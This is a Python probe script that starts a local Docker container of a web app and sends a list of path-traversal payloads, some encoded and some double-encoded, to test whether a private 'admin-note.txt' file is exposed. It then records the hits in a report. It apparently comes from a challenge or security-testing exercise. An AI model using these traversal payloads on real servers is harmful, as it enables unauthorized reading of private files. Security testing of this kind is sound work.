#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import http.client
import json
import os
import socket
import subprocess
import time
import urllib.parse
from pathlib import Path

ATTEMPT = Path(__file__).resolve().parent
RUNTIME = ATTEMPT / "docker_real_login_session_probe"
OUT = ATTEMPT / "admin_note_exposure_probe"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex02-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def http_get(port: int, path: str, cookie: str | None = None) -> dict:
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    try:
        conn.request("GET", path, headers=headers)
        resp = conn.getresponse()
        body = resp.read(1200)
        return {
            "path": path,
            "status": resp.status,
            "reason": resp.reason,
            "location": resp.getheader("Location"),
            "content_type": resp.getheader("Content-Type"),
            "body_len": len(body),
            "body_head": body.decode("utf-8", "replace"),
        }
    except Exception as exc:
        return {"path": path, "error": repr(exc)}
    finally:
        conn.close()


def wait_http(port: int, proc: subprocess.Popen[bytes]) -> None:
    deadline = time.time() + 20
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"web container exited early rc={proc.returncode}")
        r = http_get(port, "/")
        if r.get("status"):
            return
        last = r
        time.sleep(0.25)
    raise RuntimeError(f"web did not answer: {last}")


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    required = [
        RUNTIME / "data" / "admin-note.txt",
        RUNTIME / "data" / "whcms.sqlite",
        RUNTIME / "config" / "uov_public.bin",
        RUNTIME / "run" / "signer_secret",
    ]
    missing = [str(p) for p in required if not p.exists()]
    if missing:
        raise RuntimeError(f"missing saved genuine runtime files: {missing}")

    port = free_port()
    signer_port = free_port()
    name = f"whcms-codex07-adminnote-{os.getpid()}"
    cmd_script = f"""
set -euo pipefail
export APP_ROOT=/app
export DATA_DIR=/work/data
export CONFIG_DIR=/work/config
export LOG_DIR=/work/logs
export UPLOAD_DIR=/work/uploads
export DB_PATH=/work/data/whcms.sqlite
export PUBLIC_KEY_PATH=/work/config/uov_public.bin
export PRIVATE_KEY_PATH=/work/run/uov_private.json
export SIGNER_SECRET_PATH=/work/run/signer_secret
export SIGNER_URL=http://127.0.0.1:{signer_port}
export HTTP_PORT=8080
export SIGNER_PORT={signer_port}
export WS_SOCKET_PATH=/work/run/whws.sock
/app/bin/whcms-web
"""
    proc = subprocess.Popen(
        [
            "docker",
            "run",
            "--rm",
            "--name",
            name,
            "--platform",
            "linux/amd64",
            "-p",
            f"127.0.0.1:{port}:8080",
            "-v",
            f"{RUNTIME}:/work",
            "--entrypoint",
            "/bin/bash",
            IMAGE,
            "-lc",
            cmd_script,
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
    )
    try:
        wait_http(port, proc)
        raw_targets = [
            "/admin-note.txt",
            "/data/admin-note.txt",
            "/app/data/admin-note.txt",
            "/assets/admin-note.txt",
            "/assets/../data/admin-note.txt",
            "/assets/..%2fdata%2fadmin-note.txt",
            "/assets/%2e%2e/data/admin-note.txt",
            "/assets/%2e%2e%2fdata%2fadmin-note.txt",
            "/assets/%252e%252e%252fdata%252fadmin-note.txt",
            "/assets/../../data/admin-note.txt",
            "/assets/%2e%2e/%2e%2e/data/admin-note.txt",
            "/assets/..%2f..%2fdata%2fadmin-note.txt",
            "/assets/%2fapp%2fdata%2fadmin-note.txt",
            "/public-key",
            "/public-key?path=/app/data/admin-note.txt",
            "/public-key?filename=../data/admin-note.txt",
            "/public-key/../data/admin-note.txt",
            "/post/../data/admin-note.txt",
            "/post/%2e%2e%2fdata%2fadmin-note.txt",
            "/post/1/../../data/admin-note.txt",
            "/%2e%2e/data/admin-note.txt",
            "/..%2fdata%2fadmin-note.txt",
        ]
        # Add normalized variants where urlparse clients often differ from raw HTTP paths.
        targets = []
        for t in raw_targets:
            targets.append(t)
            if "admin-note" in t:
                targets.append(t.replace("admin-note.txt", urllib.parse.quote("admin-note.txt")))
        seen = set()
        results = []
        for path in targets:
            if path in seen:
                continue
            seen.add(path)
            results.append(http_get(port, path))
        admin_note = (RUNTIME / "data" / "admin-note.txt").read_text(errors="replace")
        note_lc = admin_note.lower()
        hits = [
            r for r in results
            if r.get("status") == 200
            and (
                note_lc.strip() in r.get("body_head", "").lower()
                or "the whale account is initialized during deployment" in r.get("body_head", "").lower()
            )
        ]
        report = {
            "image": IMAGE,
            "port": port,
            "admin_note_local": admin_note,
            "target_count": len(results),
            "hits": hits,
            "interesting_non404": [
                r for r in results
                if r.get("status") not in (404, 400) or "error" in r
            ],
            "results": results,
        }
        (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
        print(json.dumps({
            "target_count": report["target_count"],
            "hits": hits,
            "interesting_non404": report["interesting_non404"],
        }, indent=2))
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        out, err = proc.communicate(timeout=5)
        (OUT / "docker.stdout").write_bytes(out or b"")
        (OUT / "docker.stderr").write_bytes(err or b"")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
